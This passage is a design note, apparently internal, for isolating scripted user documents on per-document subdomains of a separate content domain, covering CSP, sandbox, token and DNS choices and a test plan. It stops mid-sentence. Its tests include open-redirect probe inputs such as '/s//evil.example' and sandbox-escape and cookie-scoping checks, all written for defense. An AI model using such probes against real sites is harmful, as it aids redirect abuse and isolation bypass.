# Separate content domain (+ per-document origins & scripted documents) — design note

**Status:** **deferred — post-V1 (refreshed 2026-12 for pickup, Round 3: per-document origins).**
Not built yet; this is the plan of record for when it ships. The motivating
feature is **scripted (JS) documents**, and **per-document origins on a separate
registrable content domain (`<docid>.slopcafe.tech`)** are the security and
storage architecture for them (§1). Within the Interoperable Context initiative,
scripted documents close the gap against the labs' native artifact and site
features — including stateful interactive tools (such as a game damage
calculator) that persist small user state in `localStorage` or `IndexedDB` and
recover it on the next visit.

The whole matter — domain split with per-document origins *and* JS support —
ships as one coherent capability: the split buys nothing a user notices until
scripts turn on, though it lands incrementally behind the `CONTENT_ORIGIN` /
`ALLOW_DOCUMENT_SCRIPTS` config ladder (§5). Three constraints are **locked**
and shape the whole design:

1. **Single-domain must stay a supported deployment.** A deployer who wants one
   origin changes nothing; multi-origin content serving is opt-in and is
   *required only* for JS (§5). Static-only single-domain is the safe default and
   stays byte-identical to today.
2. **Scripted documents must NOT be forced-public.** Private docs are scriptable
   from day one of this feature. This is the constraint that pulls the
   **content-origin capability token** (§6) into the core design rather than a
   follow-up — without it, the cookie boundary would make "private + scripted"
   impossible and JS would be a public-only tier, which we explicitly reject.
   *(Whether to stage private-only vs. both on day one is noted under open
   decisions below.)*
3. **Every document's content is served from its own stable origin,
   `<docid>.slopcafe.tech`.** Per-document origins are the **plan of record**,
   not an optional follow-up. Giving each document its own unguessable subdomain
   on a separate registrable domain is what makes `sandbox="allow-scripts
   allow-same-origin"` safe — unlocking per-document `localStorage` and
   `IndexedDB` for stateful scripted tools while isolating every document from
   `slopcafe.com` and from every other document (§1, §4, §9–§10).

This note follows the shape of [`vector-search-design.md`](vector-search-design.md):
problem → decisions → mechanics → storage & cookies → DNS/TLS → threat model →
deferred. It builds on the three-plane reframing in **GitHub issue #26**, adopts
the per-document origin architecture of
[`agent-knowledge-host-spec-PLATFORM-v2.md`](agent-knowledge-host-spec-PLATFORM-v2.md)
§7.1 (cross-referenced in §16), and supersedes the earlier flat-domain
assumption in [`agent-knowledge-host-spec-SOLO-v1.md`](agent-knowledge-host-spec-SOLO-v1.md)
§0/§5/§7 when built.

Throughout, the worked example uses `slopcafe.com` as the **app origin** and
`*.slopcafe.tech` as the **per-document content origins**, where `<docid>` is
the deterministic, DNS-safe encoding of the document's unguessable 128-bit
`public_id` (§4).

---

## Status 2026-12

Audited against `main` (`99b87e2`, 21 migrations, sanitizer `ammonia-v1.8`) as
Kyle picks this back up with the newly registered `slopcafe.tech` content domain
and adopts **per-document origins (`<docid>.slopcafe.tech`)** as the plan of
record (QL-871).

### Key architectural decisions in this refresh

- **Per-document origins (`<docid>.slopcafe.tech`) are the plan of record:**
  Because Slopcafe's existing `public_id` (`PUBLIC_ID_RE = /^[A-Za-z0-9_-]{22}$/`)
  is case-sensitive URL-safe base64 containing uppercase letters, `_` (illegal
  in DNS/TLS hostnames), and possible leading/trailing `-`, the subdomain label
  `<docid>` is a **deterministic, lossless, bijective DNS-safe encoding** of
  `public_id` — specifically 27 lowercase RFC 4648 base32 characters
  (`[a-z2-7]{27}`) over all 132 sextet bits (§4). Zero D1 schema migration,
  100% RFC 1123 & wildcard TLS valid, full 128-bit entropy preserved, O(1)
  reversible in host dispatch, and bound strictly to the route's `:id`.
- **One Worker, app Custom Domain + wildcard Workers Route:** Origin isolation
  comes from the browser hostname (`<docid>.slopcafe.tech` ≠ `slopcafe.com`,
  and `<docA>.slopcafe.tech` ≠ `<docB>.slopcafe.tech`), sharing D1 (`META`) and
  R2 (`DOCS`). Because Cloudflare **Workers Custom Domains do not support
  wildcards**, `slopcafe.com` stays `custom_domain = true` while
  `*.slopcafe.tech/*` uses a **Workers Route** backed by a proxied wildcard DNS
  record (`AAAA * → 100::`, Proxied — supported on all plans including Free)
  and covered automatically by Cloudflare's free **Universal SSL** first-level
  wildcard certificate (§4, §12).
- **Scripted sandbox gains `allow-same-origin` (still no popups in v1):**
  Scripted versions render with `sandbox="allow-scripts allow-same-origin"` in
  **both** the iframe attribute and the HTTP response CSP `sandbox` directive
  (§8–§9). Combining `allow-scripts` + `allow-same-origin` is safe here **only**
  because `<docid>.slopcafe.tech` is cross-site from the `slopcafe.com` embedder
  (preventing `window.frameElement` / `window.parent` sandbox escape), unique to
  that single document, and holds zero app credentials. Popups remain off in v1.
- **Per-document storage (`localStorage` / `IndexedDB`) with documented
  partitioning & Safari caveats:** Storage is per origin (`<docid>.slopcafe.tech`),
  persists across versions of the same document, persists across restarts when
  framed on Chrome & Firefox (consistent `(slopcafe.com, <docid>.slopcafe.tech)`
  partition), and has explicit Safari caveats (ephemeral third-party iframe
  storage across Safari quits; 7-day ITP inactivity eviction on first-party
  top-level storage; separate storage buckets between framed and top-level
  views) (§10).
- **Parent-domain cookies (`Domain=slopcafe.tech`) are harmless; PSL deferred:**
  A scripted doc could write a cookie for `Domain=slopcafe.tech`, which cannot
  cross to `slopcafe.com`, is never read by the content Worker, and cannot
  affect capability-token auth. Listing `slopcafe.tech` on the Public Suffix
  List (PSL) is an optional later hardening step (requires ≥2 years remaining
  registration and slow downstream propagation), not required for v1 (§11).
- **Static documents also move to `<docid>.slopcafe.tech` (recommended):**
  Moving *all* browser-framed `/raw` documents to `<docid>.slopcafe.tech` at
  rung 2 gives one uniform framing path, keeps bare `slopcafe.tech` unrouted or
  `404`, makes static↔scripted version promotion seamless, and keeps static
  versions strictly opaque-origin and scriptless (`sandbox allow-popups
  allow-popups-to-escape-sandbox`, no `allow-scripts`, no `allow-same-origin`)
  (§3, §4, §9).

### Codebase audit findings (preserved from Rounds 1–2)

- **Worker wrapper stack (`src/index.ts`):**
  `withAudit(wrapWithOAuth(withCors(withHeadSupport(innerHandler))))`.
  `withContentOrigin` must sit **outside `wrapWithOAuth` and `withCors`**
  (sharing `withHeadSupport` on the content branch) so `*.slopcafe.tech` never
  serves `/mcp`, `/token`, `/register`, `/.well-known/oauth-*`, or CORS
  preflights — and in multi-origin mode must exact-match `APP_ORIGIN` host,
  strictly match `<docid>.slopcafe.tech` (single canonical base32 label), and
  return opaque `404` for everything else, including bare `slopcafe.tech`
  (unless an optional bare-apex redirect is configured), multi-level subdomains,
  `*.workers.dev`, and preview URLs (§4, §12).
- **Module layout (#72):** `src/serve.ts` split into `src/serve-policy.ts`,
  `src/serve-shell.ts`, `src/serve.ts`, and `src/serve-retired-slug.ts`, plus
  `src/served-version.ts` (#43); `wrangler.toml` is gitignored
  (`wrangler.toml.example` is tracked and ships `workers_dev = true`); MCP split
  into `src/mcp.ts`, `src/mcp-apps.ts`, `src/mcp-toolset.ts`,
  `src/mcp-tools/*.ts`, and `src/mcp-app-template.html` (§13).
- **Per-version script profile:** because `H` is sanitized at write time per
  version (`src/document-write.ts`), `published_ver` and `current_ver` can
  differ, and both `POST /admin/restore` (`src/backup.ts`) and the identical-write
  no-op collapse key on the write-time sanitize step, the script profile belongs
  on `versions` (like `source_format`), not `documents`, with its own
  `sanitizer_v` stamp and included in the no-op collapse key (§9, §11).
- **Routes, #43 pinning & relative links:** four shells embed `/raw` (`/` via
  `HOMEPAGE_PUBLIC_ID`, `/d/:id`, `/s/:slug`, `/d/:id/v/:n`), while bundled
  `/docs/*` (`src/platform-docs.ts`) stays static on `slopcafe.com`; public
  `/raw` serves `published_ver` (`SERVED_VER_SQL`); `/d/:id/v/:n/raw` is
  operator-only for *both* public and private docs (so tokens need `"live" |
  "version"` scope); and sanitizer v1.6/v1.7 relative `/d/`, `/s/`, `/docs/`
  links require syntactic `302` redirects on `<docid>.slopcafe.tech` →
  `APP_ORIGIN` for `/s/*`, `/docs` / `/docs/*`, and any `/d/*` path not ending
  in `/raw` (§4, §6–§7).
- **Bearer/CORS, MCP Apps, backup & search:** app-origin Bearer API reads
  (including `CORS_ALLOWED_ORIGINS` web clients) stay on `slopcafe.com` while
  blocking uncredentialed/cookie browser `/raw` renders (§3, §11); MCP Apps
  (`docs/design/mcp-apps-design.md`, `view_document`) relies on script-free `H`
  for its shadow-root fallback (`on*=` handlers execute via `innerHTML`) and
  needs its guardrail in PR 3 before any door can write scripted versions (§11);
  `markdown.rs` already strips `<script>` subtrees; `src/backup.ts` (#9),
  `src/advisories.ts`, and `src/audit.ts` (#62) need per-version script profile
  support (§11, §13).

### Decided (plan of record) vs. open decisions for Kyle

**Decided:**
- **Per-document origins (`<docid>.slopcafe.tech`)** are the plan of record,
  with `sandbox="allow-scripts allow-same-origin"` (in both iframe attribute and
  HTTP CSP `sandbox`, no popups in v1) so scripted tools get per-document
  `localStorage` and `IndexedDB`.

**Remaining open decisions before implementation begins:**

1. **JS & interactive HTML scope:** inline `<script>` only (`script-src
   'unsafe-inline'`) vs `<script type="module">` / CDN imports /
   `wasm-unsafe-eval`? Admit `<button>`, `<input>`, `<select>`, `<textarea>`,
   `<canvas>`, `<dialog>` alongside `<script>`? **Recommendation:** keep
   `on*=` attributes stripped (require `<script>` + `addEventListener`), which
   also defends `#doc-fallback`'s `innerHTML` path (§11). Note that client-side
   calculators using `<input>`/`<button>` + `addEventListener` do **not** need
   `allow-forms` (§9).
2. **Network & popup policy:** keep `connect-src 'none'` (blocks
   `fetch`/XHR/`WebSocket`/`EventSource`/`sendBeacon`, plus `webrtc 'block'`
   where supported and `'self'` dropped from `img-src`/`font-src` on scripted
   versions — not "zero exfiltration"; see residual channels in §14) vs host
   allowlist vs `connect-src https:`? **Locked for v1 popups:** scripted frames
   omit `allow-popups` and `allow-popups-to-escape-sandbox`, paired with a
   visible "Scripted document" marker in the shell chrome and
   `Cross-Origin-Opener-Policy: same-origin` on app-origin HTML (§8–§9).
3. **Public vs private & opt-in authority:** enable scripted docs for both
   private and public documents from day one (locked constraint #2) or stage
   private-only first? **Recommendation for v1 opt-in authority:**
   **operator-only** (like `visibility`/`promote`), rather than agent-declarable
   on private docs (can be relaxed later if desired).
4. **Per-version vs per-document script profile:** **Recommendation:** store the
   script profile **per version** on `versions` (like `source_format`), derive
   sandbox/CSP from the served version's profile, include it in the
   identical-write collapse key, and treat changing it as a content write (§9)
   — rather than a mutable document-level flag.
5. **Top-level `/raw` access & standalone shell UX:** Every content-origin
   `/raw` response carries an HTTP CSP `sandbox` directive (`sandbox
   allow-scripts allow-same-origin` for scripted; `sandbox allow-popups
   allow-popups-to-escape-sandbox` for static), so top-level navigation to
   `https://<docid>.slopcafe.tech/d/:id/raw` is already origin-isolated and
   sandboxed (§8). **Recommendation:** **allow** top-level navigation (do NOT
   block via `Sec-Fetch-Dest !== "iframe"`), because opening a scripted tool
   top-level is the only way to get storage that survives browser restarts on
   Safari (§10). Open UX choice: add an explicit "Open standalone" link in the
   shell chrome for scripted docs (noting framed and standalone use separate
   storage partitions), or leave standalone access as direct URL only?
6. **Static documents at rung 2:** **Recommendation:** move **all**
   browser-framed `/raw` bytes (static + scripted) to `<docid>.slopcafe.tech`
   at rung 2 (keeping static versions opaque-origin and scriptless — uniform
   framing path, seamless static↔scripted promotion, single wildcard route,
   app-origin `/raw` becomes Bearer-only; de-risk PR 2 by shipping with
   `CONTENT_ORIGIN` unset first), rather than moving only scripted versions.
7. **Bare `slopcafe.tech` apex policy:** **Recommendation:** return opaque `404`
   (and don't even bind a bare-apex Worker route unless desired) — or add an
   optional Cloudflare edge `302` redirect `slopcafe.tech` → `https://slopcafe.com`
   if visitors typing the bare content domain should land on the app (§4, §12).
8. **JS-generated content in `/text`, search, Vectorize & packs:** scripted
   versions whose visible body is constructed by JS will yield empty/sparse text
   from `htmlToMarkdown` (`/text`, FTS5, Vectorize embeddings, context packs).
   Accept that (with authoring guidance to include static semantic markup /
   title / description), or require a non-empty static fallback body?
9. **MCP Apps (`view_document`) handling:** degrade scripted versions to a
   metadata card ("Open on the web") or serve a static-sanitized fallback
   preview (never injecting script-bearing HTML into `#doc-fallback`)?
10. **Relative on-platform links on `<docid>.slopcafe.tech`:** confirm syntactic
    `302` redirects for `/s/*`, `/docs` / `/docs/*`, and any `/d/*` path not
    ending in `/raw` → `APP_ORIGIN` (recommended; keeps R2 bytes origin-agnostic
    while preserving `/d/<id>/v/<n>`, `/manage`, and `/text` links).
11. **`slopcafe.tech` zone WAF & rate-limiting:** confirm exact-host / strict
    `<docid>.slopcafe.tech` dispatch with opaque `404` for every other host
    (`workers_dev = false` and `preview_urls = false`), and decide what
    Cloudflare WAF / rate-limiting rules to provision on the `slopcafe.tech`
    zone (§12).

### Proposed implementation plan (PR-sized slices)

1. **PR 1 — Config readers, DNS-label bijection & pure capability-token core**
   (`src/content-origin.ts`, `src/content-cap.ts`, `src/env.ts`,
   `wrangler.toml.example`): fail-safe config ladder helpers; deterministic
   lossless bijection `encodeDocOriginLabel(publicId)` /
   `decodeDocOriginLabel(label)` (22-char base64url ↔ 27-char lowercase base32
   `[a-z2-7]{27}`), `docOrigin(env, publicId)`, `parseContentHost(host, env)`;
   and pure scoped `mintContentCap` / `verifyContentCap` (`pv: 1`,
   `s: "live" | "version"`, `HMAC_PEPPER` + `CAP_EPOCH`, fail-closed if pepper
   unset).
   *Tests:* `test/content-cap.test.mjs` and `test/content-origin.test.mjs`
   (bijection round-trip across the entire `PUBLIC_ID_RE` alphabet including
   uppercase, `_`, leading/trailing `-`; non-zero trailing pad bits rejected;
   invalid label chars/lengths rejected; `parseContentHost` accepts strict
   `<27-char-base32>.<content-host>` and rejects bare `slopcafe.tech`,
   multi-level `a.b.slopcafe.tech`, `www.slopcafe.tech`, uppercase/trailing-dot,
   and unknown hosts; token round-trip, expiry, tamper, scope/doc/version
   mismatch, epoch/pepper rotation, empty pepper, config ladder).
2. **PR 2 — Outermost host dispatch & per-document static serving**
   (`src/index.ts`, `src/serve-policy.ts`, `src/serve-shell.ts`, `src/serve.ts`):
   `withContentOrigin` outside `wrapWithOAuth` + `withCors` (with
   `withHeadSupport`), exact-matching `APP_ORIGIN` host, strictly matching
   `<docid>.slopcafe.tech` for `contentHandler`, and returning opaque `404` for
   every other host (including bare `slopcafe.tech`, multi-level subdomains,
   `*.workers.dev`, and preview URLs); mandatory `hostPublicId === pathPublicId`
   check before D1 on `/d/:id/raw` and `/d/:id/v/:n/raw`; static content-origin
   `/raw` responses emitting CSP `sandbox allow-popups allow-popups-to-escape-sandbox`
   (opaque origin, scriptless); syntactic `302` link redirects (`/s/*`, `/docs`,
   `/docs/*`, and `/d/*` not ending in `/raw`, origin-validated); all four
   shells wired to `https://<docid>.slopcafe.tech/d/:id/raw` with exact per-doc
   `frame-src https://<docid>.slopcafe.tech` in `SHELL_CSP`; app-origin `/raw`
   restricted to Bearer-only in multi-origin mode; `/healthz` status block;
   wildcard route commented example in `wrangler.toml.example`.
   *Rollout note:* PR 2 is the highest-risk slice (it re-routes all traffic and
   makes app-origin `/raw` Bearer-only in multi-origin mode). **Ship PR 2 with
   `CONTENT_ORIGIN` unset in production first** to prove zero regression in
   single-domain pass-through mode, then enable `CONTENT_ORIGIN` on staging
   with the proxied wildcard DNS + Workers Route before production.
   *Tests:* unit tests for per-doc CSP builders (exact `frame-src`, CSP
   `sandbox` directive), host dispatch isolation (content host never emits
   `Set-Cookie` and ignores `Cookie`/`Authorization`; cross-document host/path
   mismatch `<docA>.slopcafe.tech/d/<docB>/raw` → opaque `404` before D1; bare
   `slopcafe.tech`, `www.slopcafe.tech`, `a.b.slopcafe.tech`, `*.workers.dev`,
   and preview URLs all `404`; `/mcp`, `/register`, `/token`, `/authorize`,
   `/login`, `/admin/*`, `/openapi.json`, `/healthz`, `/.well-known/*`, and
   `OPTIONS` all `404` on content hosts; `Host` case, default/custom port, and
   trailing-dot variants), and redirect safety (targets cannot leave
   `APP_ORIGIN`: `/s//evil.example`, `/d//evil.example`, backslashes;
   `/d/<id>/v/<n>`, `/manage`, `/text` redirect while `/d/*/raw` does not);
   `test/e2e/content-domain.sh` (single-domain byte-identity, public/private/
   historical renders on `<docid>.slopcafe.tech`, cross-doc host/path mismatch
   `404`, `#43` `published_ver` pinning, instant revoke kill, opaque `404`
   parity, `If-None-Match` `304` after gate, browser test proving static
   top-level `/raw` runs in an opaque origin `window.origin === "null"`).
3. **PR 3 — Schema, scripted sanitizer profile, `view_document` guardrail, advisories & backup/restore**
   (`migrations/0022_…sql`, `sanitizer/src/lib.rs`, `src/sanitizer.ts`,
   `src/advisories.ts`, `src/document-write.ts`, `src/backup.ts`,
   `src/contract.ts`, `src/audit.ts`, `src/mcp-tools/view-document.ts`,
   `src/mcp-app-template.html`, `openapi.json`): per-version script profile on
   `versions` (`versions.script_profile`, CHECK-pinned `'static' | 'scripted'`,
   default `'static'`), separate `sanitize_scripted` profile with its **own**
   version stamp (e.g., `ammonia-scripted-v1.0` — keeping static `sanitize()`
   and static `sanitizer_version()` byte-identical so static re-pushes do not
   mint spurious versions), profile included in `updateDocumentCore`'s
   identical-write collapse key, `view_document` guardrail keeping
   script-bearing `H` out of `#doc-fallback` (landed **before** any scripted
   writes are reachable), advisories, per-version backup/restore preservation,
   contract/OpenAPI, and audit event. **No HTTP, MCP, or admin door can select
   the scripted profile until PR 4.**
   *Tests:* `cargo test` + `bypass_corpus.rs` (static unchanged, scripted
   allowlist enforced, `markdown.rs` drops `<script>`), `test/advisories.test.mjs`,
   `test/contract.test.mjs`, `test/backup-format.test.mjs`, `test/audit.test.mjs`,
   `test/openapi.test.mjs`, `test/mcp-errors.test.mjs` (`view_document`
   guardrail), and no-op collapse test (profile change writes a new version;
   identical static re-push still collapses).
4. **PR 4 — Scripted render gate, CSP/sandbox activation & opt-in write doors**
   (`src/serve-policy.ts`, `src/serve-shell.ts`, `src/serve.ts`,
   `src/admin-documents.ts`, `src/manage.ts`, `src/login.ts`, `src/authorize.ts`,
   `src/console.ts`, `src/mcp-tools/*`): rung-3 scripted `RAW_CSP` (explicit
   `script-src`, explicit `connect-src 'none'`, `webrtc 'block'` where
   supported, `img-src data:`, `font-src data:`, CSP `sandbox allow-scripts
   allow-same-origin`) + iframe `SANDBOX` (`"allow-scripts allow-same-origin"`
   only — no popups in v1) derived from the **served version's** profile;
   visible "Scripted document" marker in shell chrome (plus optional "Open
   standalone" link per decision #5); `Cross-Origin-Opener-Policy: same-origin`
   on app-origin HTML (`/login`, `/authorize`, `/admin/console/*`,
   `/d/:id/manage`, shells); and opt-in write controls per decision #3.
   *Tests:* `test/e2e/scripted-docs.sh` + browser verification (rung-3 refusal
   in single-domain mode; static versions unchanged and opaque-origin in
   multi-origin mode; scripted headers emitting CSP `sandbox allow-scripts
   allow-same-origin` + iframe `sandbox="allow-scripts allow-same-origin"`;
   scripted doc on `<docA>.slopcafe.tech` gets real origin
   `window.origin === "https://<docA>.slopcafe.tech"` and persists state in
   `localStorage` and `IndexedDB` across reloads and across a v1 → v2 update;
   scripted doc on `<docB>.slopcafe.tech` cannot read `<docA>`'s `localStorage`
   or `IndexedDB`; scripted doc cannot read `window.parent.document` or
   `window.frameElement` and cannot strip its sandbox; `window.open` popups,
   modals, form submissions, and `fetch` are all blocked; top-level navigation
   to `<docA>.slopcafe.tech/d/<docA>/raw` retains `sandbox allow-scripts
   allow-same-origin` with popups/modals blocked and its own origin isolated
   from `<docB>`; parent-domain `document.cookie = "…; Domain=slopcafe.tech"`
   never reaches `slopcafe.com` and is ignored by the content Worker;
   mixed-profile `published_ver` vs `current_ver` and `/v/:n` rendering; shell
   "Scripted document" badge; COOP on app-origin HTML; `view_document` safe
   degradation), plus manual staging verification on `slopcafe.com` +
   `*.slopcafe.tech` covering wildcard DNS (`AAAA * 100::` Proxied), Workers
   Route, Universal SSL cert, Always Use HTTPS, HSTS (`includeSubDomains;
   preload`), and Safari framed-vs-standalone storage behavior.
5. **PR 5 — Docs, runbooks & status flip** (`docs/security-model.md`,
   `docs/http-api.md`, `docs/cloudflare-setup.md`, `docs/agent-setup-runbook.md`,
   `docs/feature-roadmap.md`, `skills/publishing.md`, SOLO spec §0/§5/§7,
   `CLAUDE.md`, `README.md`, this note, `npm run build:docs`).
   *Tests:* `npm run typecheck && npm test` (`test:docs-bundle`, `test:openapi`,
   `test:lockstep`) and `npm run test:e2e`.

---

## 1. Problem & goal

Documents render today under `<iframe sandbox="allow-popups
allow-popups-to-escape-sandbox">` (`SANDBOX` in `src/serve-policy.ts`) with
**no** `allow-scripts` and **no** `allow-same-origin`, behind a strict CSP
(`RAW_CSP` in `src/serve-policy.ts`). That static tier is safe *same-origin*
only because there is no script: the sandbox gives the frame an opaque origin,
so even though the bytes come from `slopcafe.com`, there is no script to reach
`slopcafe.com`'s cookies, session, or DOM.

The moment we want **scripted documents** (issue #3, "Consider supporting
JavaScript"), two requirements collide if we stop at a single shared content
domain:

1. **Isolation from the app origin (`slopcafe.com`):** A doc with
   `allow-scripts` served from `slopcafe.com` could script the app origin if the
   sandbox were ever misconfigured or navigated directly at `/d/:id/raw` —
   reading the operator session cookie surface, calling same-origin admin
   endpoints, or scraping CSRF nonces from `/admin/console/*`. Moving content to
   a separate registrable domain (`slopcafe.tech`) puts a hard cross-site
   boundary between documents and `slopcafe.com`.
2. **Per-document client-side state (`localStorage` / `IndexedDB`):** Useful
   scripted tools — for example, a game damage calculator saving a user's gear
   loadout, a checklist, or a personal scratchpad — need to save a small amount
   of state in `localStorage` or `IndexedDB` and get it back on the next visit.
   On a *shared* flat origin (`https://slopcafe.tech`), granting
   `allow-same-origin` would put *every* document in one shared storage jar and
   one shared DOM origin; omitting `allow-same-origin` forces an opaque origin
   (`null`) where `localStorage` and `IndexedDB` throw `SecurityError` and
   cannot persist anything at all.

The fix that satisfies both requirements cleanly is **per-document origins on a
separate registrable content domain**: serve every document from its own stable
origin, **`https://<docid>.slopcafe.tech`**, derived deterministically from its
unguessable 128-bit `public_id`. Each scripted document then runs with
`sandbox="allow-scripts allow-same-origin"` (no popups in v1):

- **Isolated from `slopcafe.com`:** distinct registrable domain (`.tech` ≠
  `.com`), zero app cookies, zero app DOM access, and cannot touch
  `window.parent` / `window.frameElement` to strip its own sandbox.
- **Isolated from every other document:** `<docA>.slopcafe.tech` and
  `<docB>.slopcafe.tech` are distinct origins, so each document gets its own
  private `localStorage` and `IndexedDB` jar.
- **No outbound API calls:** under `default-src 'none'` / `connect-src 'none'` /
  `webrtc 'block'` where supported, scripts cannot `fetch`/XHR/`WebSocket` out
  (with residual channels documented in §14).

**Goal:** make stateful scripted documents possible *without* forcing them
public, *without* breaking single-domain deployments, *without* weakening the
publication boundary (issue #43) or MCP Apps safety, and *without* moving the
load-bearing CSP/sanitize wall (plane 2 in §2) somewhere a deployer can replace
it.

## 2. Scope — which plane moves (and which must not)

From issue #26's taxonomy, the codebase has three planes. This feature touches
exactly one of them, and the discipline is in **not** touching the others:

- **Plane 1 — control/data plane** (`/mcp`, `/admin/*` JSON, write/read/search/
  pack APIs, `/openapi.json`, `/healthz`, `/.well-known/*`). Stays wholly on the
  app origin (`slopcafe.com`). Untouched.
- **Plane 2 — render wall** (`/raw` bytes + CSP + sanitize). *Its browser-framed
  bytes* relocate to per-document content origins (`<docid>.slopcafe.tech`). It
  stays **authoritative and non-optional** — this is not "frontend a deployer
  can swap," it is security infrastructure that now lives on per-document
  subdomains of a second registrable domain. The *shells* (the outer chrome at
  `/`, `/d/:id`, `/s/:slug`, `/d/:id/v/:n`) stay on the app origin and point
  *at* the document's own `<docid>.slopcafe.tech` origin. Bundled platform
  documentation (`/docs`, `/docs/:name`, `/docs/:name/raw` in
  `src/platform-docs.ts`) is build-time static Markdown with no user scripting
  and stays on the app origin.
- **Plane 3 / plane-4 chrome** (consent `/authorize`, `/login`, `/logout`,
  `/admin/console/*`, `/d/:id/manage`, `/shell.js`, homepage branding). Stays on
  the app origin. Untouched.

The single most important non-goal: **the content origins must never become a
swappable/forkable surface.** They are served by the same authoritative Worker
code, reached via `*.slopcafe.tech/*`. Issue #26's "let people roll a custom
frontend" applies to plane 4 only — never to plane 2's byte path.

## 3. Decisions (locked for when this ships)

1. **One Worker, app Custom Domain + wildcard content Workers Route** — not two
   Workers (§4, §12). Origin isolation comes from the *hostname the browser
   sees*, not from separate compute.
2. **Per-document origins (`<docid>.slopcafe.tech`) are the plan of record.**
   Every document gets its own stable origin derived bijectively from its
   `public_id` (§4). Bare `slopcafe.tech` never serves document bytes.
3. **`CONTENT_ORIGIN` is the master switch.** Unset → single-domain, static-only,
   byte-identical to today. Set → multi-origin (`<docid>.slopcafe.tech`),
   JS-eligible (§5).
4. **In multi-origin mode, the app origin emits NO browser-rendered document
   bytes (and static documents move to `<docid>.slopcafe.tech` too —
   recommended).** `<docid>.slopcafe.tech` becomes the *sole* browser iframe
   byte surface for both static and scripted docs (public, private, and
   historical versions). Static versions keep their stricter opaque-origin,
   scriptless sandbox and `RAW_CSP`; moving them at rung 2 gives one uniform
   framing path, eliminates bare-apex routing, makes static↔scripted version
   promotion seamless, and lets staging prove wildcard serving on static docs
   before scripts turn on. On `slopcafe.com`, uncredentialed and
   cookie-authenticated requests to `/d/:id/raw` and `/d/:id/v/:n/raw` return
   opaque `404` so a browser can never navigate directly to executable document
   HTML on the app origin. Programmatic **Bearer-authenticated** byte/API
   surfaces (`/text`, `/source`, `/links`, MCP, and `Authorization: Bearer`
   reads of `/d/:id`, `/s/:slug`, `/d/:id/raw`, `/d/:id/v/:n/raw` used by
   headless scripts and `CORS_ALLOWED_ORIGINS` web clients) stay on
   `slopcafe.com` — Bearer headers are never ambient in a browser navigation,
   and those responses keep non-executable headers (never relaxing `RAW_CSP` on
   `slopcafe.com`).
5. **Private docs and historical versions render on `<docid>.slopcafe.tech` via
   a short-lived capability token** minted by the app-origin shell after its
   authorization check passes (§6). This keeps "private + scripted" possible
   across the cookie boundary and preserves operator-only historical versions
   even for public documents.
6. **Scripted versions use `sandbox="allow-scripts allow-same-origin"` (still no
   popups in v1), enforced in BOTH the iframe attribute and HTTP CSP
   `sandbox`.** The script profile lives per version on `versions` (like
   `source_format`), and sandbox + `RAW_CSP` are derived from the **served
   version's** profile (§8–§9). Static versions keep `sandbox="allow-popups
   allow-popups-to-escape-sandbox"` (opaque origin, scriptless) even on
   `<docid>.slopcafe.tech`.
7. **The token substitutes for the principal/visibility check only** — never for
   the host-to-path binding (`hostPublicId === pathId`), the existence/revoked
   gate, or the publication boundary, all of which the content branch still
   enforces (§4, §6, §14). A leaked token cannot cross documents, cannot outlive
   a revoke, and a live-doc token cannot reach an unpromoted version.

## 4. Topology, DNS-safe `<docid>` encoding & host dispatch

### 4.1 Mapping `public_id` to a DNS-safe `<docid>` subdomain label

Slopcafe's `public_id` (`src/ids.ts`, `PUBLIC_ID_RE = /^[A-Za-z0-9_-]{22}$/`) is
22 characters of **case-sensitive URL-safe base64** encoding 16 CSPRNG bytes
(128 bits). Raw `public_id` **cannot** be dropped verbatim into
`<public_id>.slopcafe.tech`:

- **DNS hostnames and browser `Origin` serialization are case-insensitive**
  (lowercased automatically), which collapses uppercase/lowercase base64url
  characters and breaks case-sensitive D1 lookups on `documents.public_id`.
- **Underscore (`_`) and leading/trailing hyphens (`-`) are illegal in RFC 1123
  hostname labels** and rejected by CA/Browser Forum wildcard TLS rules
  (`*.slopcafe.tech`) and browser URL stacks. Existing production documents
  already hold `public_id`s containing uppercase letters, `_`, and `-`.

To support every existing and future document with **zero D1 schema migration**,
`src/content-origin.ts` defines a deterministic, lossless **bijection** between
`PUBLIC_ID_RE` and a single DNS-safe label:

- **Encoding (`encodeDocOriginLabel(publicId)`):** map each of the 22 base64url
  characters (`[A-Za-z0-9_-]`) to its 6-bit value (22 × 6 = 132 bits) and pack
  those 132 bits into **27 lowercase RFC 4648 base32 characters**
  (`ceil(132 / 5) = 27`, strictly `/^[a-z2-7]{27}$/`, with the 3 trailing unused
  bits forced to `0`).
- **Decoding (`decodeDocOriginLabel(label)`):** validate `/^[a-z2-7]{27}$/`,
  require the 3 trailing bits to be `0` (rejecting non-canonical labels), and
  unpack back to the exact case-sensitive 22-char `public_id`.
- **Properties:**
  - Total 1-to-1 bijection over the entire `PUBLIC_ID_RE` domain (works for both
    every real 16-byte `newPublicId()` and synthetic 22-char test fixtures).
  - Strictly lowercase `[a-z2-7]`, length 27 (well under DNS's 63-char label
    limit): no uppercase, no `_`, no `-` (never leading/trailing hyphen, never
    `xn--` Punycode prefix), 100% valid under RFC 1123 and Cloudflare's
    first-level wildcard Universal SSL (`*.slopcafe.tech`).
  - Full 128-bit unguessability preserved; O(1) pure string math in host
    dispatch; **stable for the lifetime of the document** across all versions.

Throughout this note, `<docid>.slopcafe.tech` is shorthand for
`<encodeDocOriginLabel(public_id)>.slopcafe.tech`.

### 4.2 Wrapper-stack placement & fail-closed host dispatch

`src/index.ts` exports a four-wrapper stack around `innerHandler`:

```ts
export default withAudit(wrapWithOAuth(withCors(withHeadSupport(innerHandler))));
```

Because `wrapWithOAuth` (`@cloudflare/workers-oauth-provider`) intercepts
`/mcp`, `/token`, `/register`, `/.well-known/oauth-authorization-server`, and
`/.well-known/oauth-protected-resource` **before** `innerHandler` runs — and
`withCors` answers `OPTIONS` preflights inside it — host dispatch **must** sit
**outside `wrapWithOAuth` and `withCors`** (e.g.,
`withContentOrigin(withAudit(wrapWithOAuth(withCors(withHeadSupport(innerHandler)))))`),
with `withHeadSupport` wrapping the content branch so `HEAD /d/:id/raw` keeps
working.

In multi-origin mode (`CONTENT_ORIGIN` set), `withContentOrigin` normalizes
`new URL(req.url).host` (lowercase, default port stripped; rejecting trailing
dots or malformed hosts) and dispatches **strictly**:

1. **Exact match on `APP_ORIGIN` host** (e.g., `slopcafe.com`) → app stack
   (`withAudit → wrapWithOAuth → withCors → withHeadSupport → innerHandler`).
2. **Strict `<docid>.<content-host>` match** (single label matching
   `/^[a-z2-7]{27}$/` followed by `.${contentHost}` with matching port, where
